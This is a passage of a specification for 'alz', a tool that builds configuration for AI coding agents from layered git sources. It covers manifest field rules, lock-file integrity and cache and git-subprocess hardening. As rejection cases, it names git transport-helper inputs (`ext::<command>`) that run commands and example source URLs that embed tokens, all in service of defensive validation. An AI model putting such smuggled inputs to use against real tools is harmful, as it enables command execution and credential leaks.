- A `layer.yaml` with a `stack` field is a repository's stack manifest (§5.2), and is an error
  where a layer is expected.
- A layer without `layer.yaml` is the error `layer`, as is one whose `layer.yaml` is a link, a
  folder or anything but a regular file (§5.3): ``missing layer.yaml in layer '<source>'`` and
  ``layer.yaml in layer '<source>' must be a regular file, not a link or a folder``, with
  `<source>` stripped (§10.1). The file is opened without following a link and is never read
  when it is not a regular file, so a FIFO cannot block the command. A `layer.yaml` past 1 MiB
  or not valid UTF-8 is the error `yaml` (§7.13 "YAML limits").

### 5.2 `layer.yaml` (repo stack manifest)

```yaml
stack:
  - source: github:<you>/agent-layerz-personal@v1.4.0
  - source: path:../hub/layer                  # client layer inside the client hub (§4.4)
    ref: layer-v0.3.0                          # optional pin for path sources inside a git repo
  - source: path:./.layer                      # repo layer — always last
targets: [claude, codex]
workspace:
  hub: ../hub                                  # optional; enables hub access (§4.4)
  add_dirs: [../hub]                           # emitted as each target's additional-directory setting
protected_paths: []                            # extra paths the build must never touch (§4.5)
mcp:
  enable: [context7, playwright]               # allowlist; others defined in layers stay off
budgets:
  instructions_max_lines: 400                  # build fails if composed AGENTS.md exceeds
  always_loaded_skills_max: 0                  # skills preloaded into the main session
options:
  commit_generated: true                       # default true (§8.3)
  strict_slots: true                           # missing slot = error (else warning)
memory:                                        # optional; absent: alz wires no memory (§7.14)
  id: billing-api                              # the project's memory id
docs:                                          # optional (built, TASK-180.2); absent: no docs check
  role: repo                                   # hub | repo (§9.5)
```

Supported `source` schemes: `path:`, `github:owner/repo@ref`, `git:<url>@ref`.

**Field rules** (TASK-55.3). Each error here is
`manifest` at `layer.yaml` and follows §10.1: it names the field and never prints its value. A
repository without `layer.yaml` is the error `no-manifest`.
- `stack` is required and is a non-empty list. Each entry is a mapping with `source` (text, one of
  the schemes above), optionally `ref`, and nothing else.
- `ref` is text that does not start with `-`, holds no `..` and holds only ASCII letters, digits,
  `.`, `_`, `/`, `+` and `-`. A `ref` that is a list, a mapping or a number is an error that names
  `stack[<n>].ref` (TASK-61). `ref: 1.10` is the number 1.1, so a ref that looks like a number is
  quoted: `ref: "1.10"`. `ref` pins a `path:` source (§6). A
  `github:` or `git:` source carries its ref after `@`; a `ref` field on such an entry is checked
  but has no effect.
- `targets` is a list of target names (§8), `claude` when absent. Any other name is an error that
  names `targets[<n>]`. `targets` is a list of target ids (**Target ids**, below):
  an entry that is not a target id is that error, and a target id that no adapter renders is the
  error `target` of §8 **Targets without an adapter**.
- `workspace.hub` and each entry of `workspace.add_dirs` are non-empty paths relative to the
  repository: not absolute and not starting with `~`. A `\` is read as `/`, the path is
  normalised and a trailing `/` removed. Among the additional directories the hub comes first, and
  duplicates are dropped.
- `protected_paths` is a list of text. `mcp.enable` is a list of server ids (§7.7). An entry that
  is not a server id is a schema error.
- `budgets.instructions_max_lines`, `budgets.instructions_max_bytes` (32768 when absent, Codex's
  `project_doc_max_bytes`) and `budgets.always_loaded_skills_max` are whole numbers, 0 or more. A
  float without a fractional part, such as `2.0` or `1e3`, counts as a whole number (decision-28).
- `options.commit_generated` and `options.strict_slots` are `true` or `false`, and `true` when
  absent.
- `memory.id` (built, TASK-153.3) is required when `memory` is there and follows the account name
  rule (§7.13 "Account names"): a missing, non-text or malformed `id` is an error that names
  `memory.id` and never prints the value. `memory` opts in to the project memory store (§7.14).
  A `memory` that is null counts as absent.
- `docs` (built, TASK-180.2; the check is built for the repo role, TASK-180.3, and planned inside `alz check`, TASK-180.5) follows "The docs section" below; a `docs` that is null counts as
  absent.
- `mcp`, `workspace`, `budgets`, `options` and `memory` are mappings with only the fields above.
- An optional field or section whose value is null, written as nothing, `~` or `null`, counts as
  absent (an empty `mcp:` is no `mcp`). A required field that is null, such as `stack:` with
  nothing after it, is reported as missing.

**Target ids** (decision-40; TASK-105 adds the type, TASK-106 uses it). A target id names an
agent tool that alz may write configuration for. It is 1 to 32 characters: a lower-case ASCII
letter, then lower-case ASCII letters, digits and `-`, which is `^[a-z][a-z0-9-]{0,31}$`. So
`claude`, `codex` and `antigravity` are target ids, and `Claude`, `9x`, `my_tool` and an empty
text are not. Alz reads every target through this grammar:
- `targets` takes any target id (field rules, above).
- The top level of `settings.yaml` (§7.9), the keys of an alias in `models.yaml` (§7.8) and the
  folders of `targets/` (§4.1, §7.11) take any target id as well. Such a section or folder for an
  id that is not in `targets` is still read and checked as those sections say, as far as a check
  does not need the target's adapter, gives no diagnostic of its own and is never written, and a file of such a `targets/<id>/`
  folder gives no `raw passthrough` warning (§7.11), because the warning is for a file that is
  written. So a shared layer can carry sections for a tool that some of its users do not build for.
- The `account` map (§7.13) and `alz use` name families of account folders, `claude` and `codex`,
  not adapters, and take only those two.

**Source forms** (TASK-55.3). A `source` prints back as the text it was read from, byte for byte
(`layer.lock` and `allowed.yaml` store that text). Each error is `manifest` at `layer.yaml` and
names `stack[<n>].source`, never its value:
- `path:<dir>`: `<dir>` is not empty.
- `github:<owner>/<repo>@<ref>`: `<owner>` and `<repo>` are non-empty, hold only ASCII letters,
  digits, `.`, `_` and `-`, do not start with `-` and are not `.` or `..`.
- `git:<url>@<ref>`: `<url>` is not empty, does not start with `-` and names no transport
  helper (**Transports**, below).
- The ref is what follows the last `@`; it is not empty, holds no `:` (an `@` before a `:` is the
  user of a scp-like address, so `git:git@host:o/r.git` has no ref and is refused) and follows the
  `ref` rule above.
- A `https://` or `http://` scheme is matched ignoring case; the authority of a URL ends at the
  first `/`, `\`, `?` or `#`.

**Transports** (TASK-55.4). git reads `<helper>::<address>` as a request to run
`git-remote-<helper>`, and `ext::<command>` runs a command. A `git:` source whose text after `git:`
starts with ASCII letters, digits, `+`, `-` or `.` (possibly none) and then `::` is the error
`manifest` at `layer.yaml`, naming `stack[<n>].source` and saying that the URL must not be a
transport helper (`<helper>::<address>`). It is checked first, so `git:https::https://token@host/x.git`
is refused as a helper and the token is not printed. A remote `git:` or `github:` source is cloned
with `https` and `ssh` only (§6 "Git subprocesses").

**Credentials in a source** (TASK-65). A `git:` URL must not hold credentials. For a URL with
`://` the rule is applied to the whole text after `git:`, so a source without a ref
(`git:https://token@host/x.git`) is refused as holding credentials, not read as a URL and a ref cut
at the credentials' `@`:
- an `http://` or `https://` URL with a user name or password (`https://user@…`,
  `https://token@…`, `https://user:token@…`) is refused;
- any other URL with `://` whose user part holds a `:` (a password) is refused.

Any other text is a scp-like address, `[user@]host:path`. Its user part is what precedes the first
`@` of its first `/`-separated segment, and it is refused when that holds a `:`. The `@<ref>` is
left out first, when the last `@` starts a ref that is not empty and holds neither `:` nor `/`; a
ref that holds a `/` cannot be told from a host and a path, so the whole text is checked. So
`git:git@host:repo.git@v1`, `git:host.invalid:client.git@v1` and `git:x:y@v1` are accepted, and
`git:me:token@github.com/o/r` and `git:user:token@host:repo@v1` are refused. A scp-like source whose
ref holds a `/` and whose host and path hold a `:` before it (`git:host:repo.git@feature/x`) is
refused as holding credentials, because it cannot be told from `user:token@host/…`.

A user name alone stays allowed for `ssh://` and the scp-like form, as in
`git@github.com:owner/repo.git`. The error is `source`, with no location and the message
`a git: source in layer.yaml holds credentials in its URL; remove them and use a git credential
helper`. The source is never printed, so the token does not reach the terminal, `layer.lock` or
`allowed.yaml` (TASK-71).

**The docs section** (reading and validation built, TASK-180.2; the repo role's check built, TASK-180.3; the sources rules planned, TASK-180.4; the check inside `alz check` planned, TASK-180.5; decision-55). `docs` turns on the documentation check
of §9.5 and says how it reads this repository. Only the repository's own `layer.yaml` sets it:
`docs` in a layer's `layer.yaml` (§5.1) is an unknown field, so there is nothing to merge across
the stack and no layer can lift or narrow a rule another one set. `alz check docs`, `alz check`
and `alz check --lock-only` therefore read the same settings, from the repository alone. Without
`docs` alz checks no docs, and every command behaves as before. An example with every field, the
defaults written out:

```yaml
docs:
  role: repo                         # required: hub | repo (§9.5 "Roles")
  folders: [docs]                    # the doc folders; [docs] when absent
  front_matter: [status]             # keys required besides created, last-reviewed and owner
  history_ids: ["T-<n>"]             # task id templates besides task-<n> (§9.5 "History ids")
  ignore: ["docs/api/generated/**"]  # globs the content rules leave out
  sources:
    folder: sources                  # sources when absent
    manifest: MANIFEST.md            # MANIFEST.md when absent
    checksums: SHA256SUMS            # SHA256SUMS when absent
  allow:
    - path: docs/domain/order-history.md
      rules: [DOC104]
      reason: the domain has an order history; the heading names it, not the doc's past
```

Each error is `manifest` at `layer.yaml`, names the field by its key path (`docs.allow[2].reason`)
and never prints its value (§10.1 "Schema errors"):
- `docs` is a mapping with only the fields above (`alz lint` reports every error of the section at once), `sources` a mapping with only `folder`,
  `manifest` and `checksums`, and each entry of `allow` a mapping with only `path`, `rules` and
  `reason`. A field that is null counts as absent, as in the rest of the manifest.
- `role` is required: `hub` or `repo`.
- A *docs path* (an entry of `folders`, `sources.folder`, `allow[<n>].path`) is read as
  `workspace.hub` is (a `\` is read as `/`, the path is normalised and a trailing `/` removed), and
  must mean the same on every platform. It is not empty (nor only white space), not absolute, does
  not start with `~` or with a Windows drive (one ASCII letter and `:`, as in `C:/x`, `C:\x` and the
  drive-relative `C:x`; a leading `\\?\` is absolute already), has no `..` segment (looked for in the
  path as written, once `\` is read as `/`, so `a/../b` is refused), is not `.` once normalised and
  holds no control or format character (class 1 of §10.1). Its first segment is not `.git`,
  compared after the case folding of §4.3, so no doc folder, sources folder or allow path starts inside
  the repository's git data. Nor does it hold a `:` after its start,
  because `:` is the drive and stream separator of Windows (`docs:stream` names an NTFS alternate data
  stream of `docs`), so a path that is one thing on Linux would be another on Windows. It has at most
  1024 bytes and each segment at most 255. A segment has no leading or trailing white space, does
  not end in `.` and is not a Windows device name: `CON`, `PRN`, `AUX`, `NUL`, `COM1` to `COM9`, `LPT1`
  to `LPT9`, `CONIN$` and `CONOUT$`, compared ignoring ASCII case, with or without an extension
  (`con.txt`). Docs paths are compared after the case folding of §4.3.
- `folders` is a list of 0 to 64 docs paths, `[docs]` when absent. A duplicate after the case folding
  is dropped. A folder inside another listed one is read once; that is the reading of the check
  (TASK-180.3), and the manifest keeps both. An empty list leaves only the root files (§9.5) to the
  content rules.
- `front_matter` is a list of 0 to 32 key names, each matching `^[a-z][a-z0-9_-]{0,63}$`.
  `created`, `last-reviewed` and `owner` are always required (§9.5 "Front matter"); listing one
  again changes nothing.
- `history_ids` is a list of 0 to 16 templates (§9.5 "History ids"). `task-<n>`, a Backlog.md
  task id with the default prefix, is always used; listing it again changes nothing. A template
  outside the grammar is an error naming its entry.
- `ignore` is a list of 0 to 256 globs in the syntax of `protected_paths` (§4.5), compared after the
  same case folding. Every text is a glob in that syntax, so only a blank one (empty or only white
  space), one of more than 512 characters and one with a control or format character are refused.
- `sources.folder` is a docs path. `sources.manifest` and `sources.checksums` are file names:
  one segment of 1 to 255 bytes that holds no `/`, `\`, `:`, control or format character, has no
  leading or trailing white space, does not end in `.` (so is not `.` or `..`) and is not a Windows
  device name (as for a docs path segment). After case folding they differ from each other and from `.gitignore`; the error names
  `docs.sources.checksums` (or `docs.sources.manifest` when only that one is written), or the name
  that is `.gitignore`.
- `allow` is a list of 0 to 256 entries. `path` is a required docs path, naming a file or a
  folder. `rules` is a required, non-empty list of rule ids of the catalogue of §9.5; an id that is
  not in it is an error naming `docs.allow[<n>].rules[<m>]`. `reason` is required text, not empty
  once white space is trimmed, of at most 500 characters and without control or format
  characters; alz never prints it. A rule listed twice in one entry is read once. A second entry that
  names a rule for the same path as an earlier entry (paths compared after the case folding) is an
  error naming the second, `docs.allow[<n>]`. A list with more entries than its limit is an error
  naming the list, such as `docs.folders`.

`docs` is a new manifest field, so a repository that sets it needs the minor release that adds it
(0.7.0 unless another release comes first): an older alz refuses the manifest because the field is
unknown. Repositories without `docs`, the generated output and the lock format do not change.

### 5.3 `layer.lock`

Generated by `alz build` / `alz update`. Records each layer's resolved revision
(commit SHA), a content hash, and the hash of every generated file. Used by `alz check`.

The lock is repository content, so it is untrusted. A layer `sha` that is not 40 or 64
lowercase hexadecimal characters makes the lock invalid, and the build stops before any cache
path is built from it.

**Reading the lock** (TASK-55.3, decision-33). `layer.lock` is read as at most 1 MiB of strict
UTF-8 and parsed as one JSON document nested at most 127 levels deep: the top-level value is
level 1, so at most 127 arrays or objects lie inside one another and a 128th is refused. A duplicate
key in any object makes the lock invalid, as does a `lockVersion` other than 1. An invalid lock is the error `lock` at
`layer.lock` (§10.1), and stops the command before any of its values is used. A key of `files`
that names a `.env` file (see "`.env` files" below) makes the lock invalid in the same way: an env
file is never read, so the lock cannot list one and no such path is ever opened. The diagnostic
names the lock and the entry by its number, never the key.

**What the content hash covers.** The path and content of every regular file of the layer, in
code point order (name order, §6), except `.env` files (never read), `.DS_Store`, and anything
under `.git` or `node_modules`. Symbolic links and other non-regular entries are not hashed.
The file mode is not part of the hash, so the hash alone does not notice a changed executable
bit. The bytes are hashed as they are, so a file whose line ends git converted has another hash
(§4.3 "Line ends").

**Byte layout** (TASK-65). The content hash is the lowercase hexadecimal sha256 of one text
made of a record per file, in name order: the file's path relative to the layer directory,
with `/` between segments, then a NUL (U+0000), then the lowercase hexadecimal sha256 of the
file's bytes, then a line feed (U+000A). The records are joined with nothing between them and
the text is hashed as UTF-8. A path never holds a NUL and every digest has 64 characters, so
the text is unambiguous. `layer.lock` stores the hash in the layer entry's `contentHash` as
`sha256:` followed by those 64 characters, and the check compares that text exactly.

**`.env` files.** A `.env` file is a file whose own name, the last segment of its path, starts
with `.env`: `.env`, `.env.dev` and `.envrc` are, while `env.md`, and a file `x` inside a
folder named `.env`, are not. A `.env` file is never read and not hashed. The build reports
each one as the error `env-file`, and account resolution counts a layer that holds one as a
cache miss (`layer-invalid`), after the content check.

**File names** (TASK-65). Every name the walk of a layer lists must be valid Unicode, so that
it has exactly one UTF-8 form: files, folders, links and other entries alike, which is more
than the hash covers. The walk lists every entry, including those inside a folder whose name is
not valid, but never enters the skipped names (`.git`, `.DS_Store`, `node_modules`). A name that
is not valid Unicode, such as one holding the byte 0xFF on Linux or a lone surrogate on Windows,
makes the layer invalid. The test is the one Rust's `OsStr::to_str` makes. The build stops with
the error `layer` and the message `a file or folder name in layer '<source>' is not valid
UTF-8; rename it`, with no location. `<source>` is the stack entry, stripped as in every
diagnostic (decision-26, class 1), and the name itself is never printed. Account resolution
counts such a layer as a cache miss (`layer-invalid`). A path that a pinned layer's git tree
lists must be valid UTF-8 too, and is refused with the same error before anything is written
(§6). APFS and HFS+ refuse such a name when a file is created, so on macOS it can occur only on
another file system.

A name that is valid Unicode but holds a control or format character also makes the layer
invalid (TASK-55.6). Such characters are U+0000 to U+001F, U+007F to U+009F, U+2028, U+2029 and
every character of category Cf, the set §10.1 strips as class 1. Layer file names reach generated
paths and the sources of generated headers (§4.3), where a line feed would start a new line of
YAML frontmatter. This check follows the one for a name that is not valid Unicode, and it covers
the same names, the paths of a pinned layer's git tree included. The build stops with the error
`layer` and the message `a file or folder name in layer '<source>' holds a control or format
character; rename it`, with no location, and the name itself is never printed. Account resolution
counts such a layer as a cache miss (`layer-invalid`, TASK-55.6).

A name that is valid Unicode but not a safe relative path (`SafeRelPath`, §6: a backslash, a
`.` or `..` segment, or a `.git` segment in any case, with or without a trailing dot or space)
makes the layer invalid in the same way, and the check follows the one for a name that is not
valid Unicode. Account resolution counts it as a cache miss (`layer-invalid`). The build reports
it, like a file or folder that cannot be read, with the message of §6 step 2 (`layer '<source>'
holds a file that cannot be read or a name that is not allowed`) when the layer is read in place;
§6 step 2 gives the message for a clone and for a `tree2@` entry.

The order of the checks is fixed, so that the reason never depends on the order in which the
file system lists names. Account resolution walks the layer, stopping at entry 2001 (§7.13 "No
fetch on resolve"). It then checks, and the first that fails decides the miss: too many entries
(`unreadable`), a name that is not valid Unicode (`layer-invalid`), a name with a control or
format character (`layer-invalid`), a name that is not a safe relative path
(`layer-invalid`), reading each file within 16
MiB in all (`unreadable`), the content hash (`content-hash`), a `.env` file (`layer-invalid`),
then `layer.yaml`. The entry limit comes first so that the walk never goes past entry 2001. In
the build the name check comes first, before the content hash is computed or compared (below),
`layer.yaml` is read or any `.env` file is reported. A file of more than 16 MiB is unreadable in the
build too, at the place of a file that cannot be read in that order (the 16 MiB in all are not
limited there).

**Cache integrity.** When a layer is read from the layer cache (§6), the lock has an entry for
the same `source`, and that entry's `sha` equals the commit just resolved, the layer's content
hash is computed over the cache directory and must equal the lock's, before `layer.yaml` is
required or parsed. A mismatch means the entry was edited or replaced after it was written. Every command
that rebuilds stops with an error that names the layer by its lock entry and source, gives its
cache directory and says to delete that directory: `build`, `check`, `diff`, `doctor`, `ls`,
`explain`, `lint` (on a repository), and `init`, where the error is a warning and no identity
is set. The message never contains file content. It is the error `cache`, no location, and reads
`cached layer '<name>' (<source>) no longer matches layer.lock: its files in <dir> changed after
they were cached; delete that directory and rebuild`, where `<name>` is the lock entry's name,
`<source>` the stack entry as written and `<dir>` the entry's directory in the cache, the last
two stripped (decision-26, class 1). Nothing is compared when the lock has no entry
for the source, or its `sha` differs (the ref moved, so new content is expected), or the layer
was just fetched or written rather than read from the cache. These commands treat "no entry" as
new content; account resolution (§7.13) does not (TASK-50.9), since it must treat anything it
cannot verify as a cache miss. An unpinned `path:` layer is a working tree, not a cache read,
and these commands do not check it; account resolution does check one outside the repository
against the lock (§7.13). For every layer, `layer.yaml` must be a regular file, never a link or a folder. The
check is `verifyCachedLayer`, which returns `ok` or `miss`; the account reader (§7.13,
TASK-50.9) uses it and treats a `miss` as a cache miss.

Two cache reads are also checked without the lock (§6): a `tree2@` entry against its git tree,
and an existing git entry against a fresh clone of the same commit.

A malicious lock still decides which commit and which cached copy a git source asks for. It can
serve a commit the remote has since removed, as long as that commit is cached, and skip the
network fetch, so no credential prompt appears. It cannot make a source read another URL's
entry (§6) or an entry whose content is not what the lock recorded.

---

## 6. Resolution algorithm

1. Read `layer.yaml` from the repo and resolve each `source` to a local directory at the
pinned revision (using the lock unless `alz update` is run).
A layer read from the cache is checked against the lock (§5.3). The cache is
`$XDG_CACHE_HOME/agent-layerz` (default `~/.cache/agent-layerz`), located as "The layer
cache" below says. A `github:` or `git:` layer
is the directory `git2-<sha256 of what is cloned, in hex>@<commit sha>`, where what is cloned
is the remote URL exactly as it is passed to git (for `github:owner/repo`,
`https://github.com/owner/repo.git`), or for a local repository its canonical absolute path.
The URL is not rewritten, so two different URLs never share an entry and the same text always
maps to the same one. An entry from an older version with a different name is ignored and
fetched again, and is never removed. The entry is written from the commit's tree, as a pinned
`path:` layer's entry is ("Writing and verifying an entry" below), never by a checkout: git clones
the source without one (`git clone --no-checkout`) into a temporary folder of the cache, resolves
the ref to a commit, lists that commit's tree (`ls-tree -r`) and writes each file from its blob
(`cat-file --batch`), checked against its id, with mode `0644`, or `0755` when the tree records an
executable. The tree rules of "Pinned `path:` layers" apply: links and submodule entries are
skipped, and unsafe paths and paths that one file system would merge are refused. The temporary
clone is removed, and the entry holds no `.git`. So no `core.autocrlf`, `core.eol`, attributes
file or filter of the machine, and no attribute of the layer's own repository, changes a byte:
the same commit gives the same files and content hash on every machine (TASK-151.2, §4.3 "Line
ends"). A cached git entry that already exists is not trusted over
a fresh clone: when the lock has no entry to check it against, the build clones the commit,
compares the two content hashes, discards the clone and stops with the "delete that directory"
error on a difference. The error is `cache`, no location: `cached layer '<source>' differs from
a fresh clone of the same commit: its files in <dir> changed after they were cached; delete that
directory and rebuild`. A cache entry must be a real directory, never a link.

**The layer cache** (TASK-52, TASK-53). Every command that resolves the stack (the list in
§5.3 "Cache integrity") locates the cache in the same way, with the same function as account
resolution (§7.13):
- It is `$XDG_CACHE_HOME/agent-layerz` when `XDG_CACHE_HOME` is an absolute path. An empty
  or relative value counts as unset, as the XDG Base Directory specification says.
- Otherwise it is `$HOME/.cache/agent-layerz`, with `HOME` as §7.13 "Environment" defines
  it. If that is not an absolute path either, the command stops with the error `cache`, no
  location, and the message
  `cannot locate the layer cache: set HOME or XDG_CACHE_HOME to an absolute path`.
- A link in the cache root's own path is followed, because the person chose that path.
  alz resolves the path one component at a time and checks each resolved prefix before it
  looks at the next one (§9.1).
- A cache root that touches an account folder (§9.1) is refused before anything in it is
  looked at. The error is `cache`, no location, with the message `the layer cache at <dir>
  touches an account folder or the home folder; set XDG_CACHE_HOME to another folder`.
- An absolute `XDG_CACHE_HOME` that puts the cache root inside the repository being built,
  compared both as written and as real paths, is refused. The error is `cache`, no
  location, with the message `the layer cache at <dir> lies inside the repository; set
  XDG_CACHE_HOME to a folder outside it`.
- Each missing folder of the cache root is created with mode `0700`. An existing folder
  keeps its mode.
- A cache root that the effective user does not own, or that group or others can write, is
  refused, because what a stranger can write there would be read as a layer (as §7.13 "Both
  files" refuses such a file). The mode and the owner are those of the handle that is kept,
  read with `fstat`. The error is `cache`, no location, with the message `the layer cache at
  <dir> is not owned by you or can be written by group or others; fix its owner and mode, or
  set XDG_CACHE_HOME to another folder`. Each entry is opened relative to that handle, and one
  that another user owns is the error `cache`, no location: `cache entry <name> in the layer
  cache at <dir> is not owned by you; delete it and run alz again`.

- A cache entry that is a link or any other name but a folder is the error `cache`, no
  location: `cache entry <name> in the layer cache at <dir> must be a folder, not a link or a
  file; delete it and run alz again`. An entry that was removed while alz used it gives
  `cache entry <name> in the layer cache at <dir> was removed while alz used it; run alz again`.
- Any other failure to open or create the cache root is the error `cache`, no location:
  `cannot use the layer cache at <dir>`. The message names no operating system error. A
  failure to create or use a temporary entry in the open root, to write into it or to move it
  to its name, is the error `cache`, no location, with the message `cannot store '<source>' in
  the layer cache at <dir>` ("A failed fetch" below), because it is the layer that cannot be
  stored.

`<dir>` is stripped as in every diagnostic (decision-26, class 1), and `<name>` is the entry's
own name (`git2-<hex>@<sha>`, `tree2@<id>` or `pathref@<hex>-<sha>`). The entries inside the
cache are never followed through a link (above).

**The layer cache on Windows** (planned: TASK-175.9 builds it, after TASK-175.6 and TASK-175.7;
decision-53). A Windows build of alz locates and trusts the cache differently. Every other rule of
"The layer cache" holds there.
- The cache root is `%LOCALAPPDATA%\agent-layerz\cache`. `XDG_CACHE_HOME` and `HOME` are not read
  on Windows. Git Bash sets `HOME` and PowerShell and `cmd` do not (`docs/windows-spike.md` fact
  7), so reading it would give one machine two caches.
- `LOCALAPPDATA` must be an absolute path: a drive and a root (`C:\…`) or a UNC path
  (`\\server\share\…`), after a `\\?\` prefix is removed. An unset or empty value, a path relative
  to a drive (`C:x`) and a path from the root of the current drive (`\x`) are not absolute. The
  command then stops with the error `cache`, no location, and the message `cannot locate the layer
  cache: set LOCALAPPDATA to an absolute path`.
- No folder on the way to the cache root may be a link (§9.1 "Links on Windows"), from the root
  of the drive or share down to the cache root itself. Unlike on Unix, a link in the cache root's
  own path is not followed. A link on the way is the error `cache`, no location: `the layer cache
  at <dir> lies under a link (a junction, a symbolic link or another reparse point), which alz
  does not follow on Windows; set LOCALAPPDATA to a path without one`.
- A cache root that touches an account folder (§9.1) or lies inside the repository is refused as
  above. Those messages name `LOCALAPPDATA` where they name `XDG_CACHE_HOME`.
- A missing folder of the cache root is created with no security descriptor of its own, so it
  inherits the access control list of the folder above it.
- alz trusts the cache root by its location. On Windows it checks neither the owner nor the mode
  of the cache root or of an entry, so the owner and mode rule above does not apply there. The
  access control list of `%LOCALAPPDATA%` grants full control to `SYSTEM`, `Administrators` and
  the user only, and a new folder below it inherits that list (fact 7b). An owner check would refuse the cache in
  every elevated session, where Windows makes `Administrators` the owner of a new folder, not the
  user (fact 7b). What a stranger could plant in an entry is still checked against `layer.lock`
  (§5.3) and against a fresh clone (above). macOS and Linux keep the owner and mode checks.
- Limit: a `%LOCALAPPDATA%` whose access control list was widened by hand is trusted anyway,
  because alz reads no access control list. A later decision may add a check if a maintained crate
  offers one by handle through a safe API (decision-53).

**Layers in or around an account folder** (TASK-52). Every command that resolves the stack
finds the directory of a `path:` layer, pinned or not, and of a local `git:` source, from the
path as written:
- relative to the repository root;
- one component at a time;
- following each link itself;
- checking each resolved prefix before it looks at the next one.

A directory that touches an account folder (§9.1) stops the command before any name in it
is looked at, and before git runs there, whether or not a link planted in the repository
leads to it. An account folder that is itself reached through a link counts as that folder:
alz lists `$HOME` for the names it knows (`~/.claude`, `~/.claude.json`, `~/.codex`,
`~/.claude-*` and `~/.codex-*`), reads each with `lstat`, and for each that is a link takes the
real path it leads to as an account folder too, so a layer in `~/dotfiles/claude` is refused
when `~/.claude-x` is a link to it. Only the names in `$HOME` are looked at, never what an
account folder holds. The error is `source`, no location, with the message `layer '<source>' touches
an account folder or the home folder; alz never reads there`. `<source>` is stripped.

Files inside a layer, a cache entry or a temporary clone are then opened relative to the
folder that holds them, never through a link. Each check of type and size is made with
`fstat` on the handle that is read (decision-27), so a name swapped for a link or a pipe
between two calls cannot change what was checked.

A `path:` layer whose directory is not there, or is not a directory, whatever the reason (a
missing folder on the way, a name on the way that is not a folder, more than 40 links, or
another failure of the operating system), is the error `source`, no location, with the message
`layer directory not found for '<source>'`. A pinned `path:` layer whose ref does not give a
layer tree is the error `source`, no location: `cannot resolve ref <ref> for '<source>': not a
git repo, unknown ref, the layer did not exist at that ref, or its path is not a plain
directory there`. The walk that opens a layer directory has its own words for a failure when a
caller reports it for a layer given as `<source>`: the error `layer`, no location, `layer
'<source>' is not a directory` for a missing name or a name that is not a folder, and `layer
'<source>' cannot be opened` for too many links or any other failure; an account folder or the
home folder is the error `source` above in every case. Stack resolution uses the first two
messages of this paragraph.

**A failed fetch** (TASK-65). Three git steps can fail for a `github:` or `git:` source: the
clone, `git rev-parse` of the ref as a commit (of the lock's `sha` when the lock has an entry
for the source), and the reads of that commit's tree (`ls-tree`, `cat-file`). Any of them stops the command with the
error `source`, no location and the message `cannot fetch '<source>': <line>`. `<source>` is
the stack entry as written, ref included; it holds no credentials (§5.2). `<line>` comes
from the standard error of the git call that failed, in this order:
1. decode it as UTF-8, with U+FFFD in place of each invalid sequence;
2. split it at each line feed (a carriage return does not end a line);
3. remove control and format characters from each line (decision-26, class 1);
4. remove Unicode White_Space from both ends of each line;
5. take the first line that is not empty.

When no line is left, the message is `cannot fetch '<source>'` with nothing after it.
`<source>` is stripped as in step 3. Git's standard error carries what the remote and the
transport (for example `ssh`) wrote, so it is untrusted. Nothing else of git's standard
output or standard error is printed. Git and the programs it starts, such as `ssh`, never
prompt: alz runs them so that they cannot reach the terminal ("Git subprocesses" below),
because alz could neither see nor sanitise what they write there. A key with a passphrase
therefore has to be in an agent, and a host whose key is not yet known fails the fetch with
the message above (TASK-70).

Once git has succeeded, a failure to read the clone or an existing entry for the hash
comparison above, or to move the clone into the cache, is not a fetch failure:
- a name that is not valid UTF-8 is the §5.3 "File names" error;
- anything else is the error `cache`, with no location and the message
  `cannot store '<source>' in the layer cache at <cache directory>`.

**Git subprocesses** (TASK-63, TASK-70; decision-24). Every git call that resolves a source
(`clone`, `rev-parse`, `ls-tree`, `cat-file`) runs the `git` found on `PATH`, with
an argument list and no shell. A revision follows `--end-of-options`, and `--` comes only
before paths. Refs and object ids are validated before they are used (§5.2, §5.3).
- **Version.** alz needs git 2.30 or later, the first version whose `rev-parse` accepts
  `--end-of-options`.
  - Before the first git call of a command, and only when a source needs git, alz runs
    `git version`.
  - A version below 2.30 stops the command with the error `git`, no location, and the
    message `alz needs git 2.30 or later; found <version>`. `<version>` is the version
    git printed, stripped.
  - Output that does not read as `git version <major>.<minor>…` gives
    `an unreadable version` in place of `<version>`, and a git that cannot be started gives
    `found none`.
  - The note on 2.45 (`GIT_NO_LAZY_FETCH`, below) still applies, and so does the advice to
    use 2.45.1 or later when a local `git:` source may be an untrusted repository
    (`docs/target-facts.md` §11).
- **Environment.** Each call gets alz's own environment with these changes and no others:
  - Removed: `GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`, `GIT_OBJECT_DIRECTORY`,
    `GIT_ALTERNATE_OBJECT_DIRECTORIES`, `GIT_COMMON_DIR`, `GIT_NAMESPACE` and
    `GIT_CEILING_DIRECTORIES`, which point git at another repository. Also removed:
    `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG_COUNT` and every `GIT_CONFIG_KEY_<n>` and
    `GIT_CONFIG_VALUE_<n>`, which carry the `-c` options of a parent git.
  - Set: `GIT_TERMINAL_PROMPT=0`.
  - A clone of a source classed as a remote may use `https` and `ssh` only. It is run with
    `-c protocol.allow=never -c protocol.https.allow=always -c protocol.ssh.allow=always`,
    with `GIT_PROTOCOL_FROM_USER=0`, and with `GIT_ALLOW_PROTOCOL=https:ssh`. git uses
    `GIT_ALLOW_PROTOCOL` before every `protocol.*.allow`, the user's configuration included,
    so this is the setting that a user's `protocol.ext.allow=always` cannot undo. A
    `GIT_ALLOW_PROTOCOL` of the user's own can only narrow it: the value is cut down to the
    `https` and `ssh` that it names, and is empty, allowing nothing, when it names neither
    (§7.12). A remote URL that is not `https` or `ssh` (`http://`, `git://`, `file://` by way of
    a rewrite) therefore fails the clone with the failed fetch of "A failed fetch".
  - A clone of a local `git:` source is run with `--no-local`: git copies the objects through its
    own transport, and never hard-links the source's object files into the cache.
  - Every call that reads a layer's tree, a pinned `path:` layer's or a clone's, also sets `GIT_NO_REPLACE_OBJECTS=1`,
    `GIT_NO_LAZY_FETCH=1` and `GIT_LITERAL_PATHSPECS=1` (below).
- **Which git.** alz looks `git` up once per run, in the `PATH` of its own environment, folder
  by folder, and takes the first regular file with an execute bit. An empty entry and a relative
  entry are skipped, because they name the working directory, which may be the repository being
  read. The version check and every call run that one absolute path. When no folder holds git
  the error is `found none` (above). A copy of alz that cannot be started, as when the running
  executable has gone, is the error `git` with no location and the message `alz cannot find its
  own executable, which it needs to run git`. git and its version check are started only when a
  source needs a clone or a pinned `path:` layer reads its tree: a layer that the lock pins and
  the cache holds is read without them.

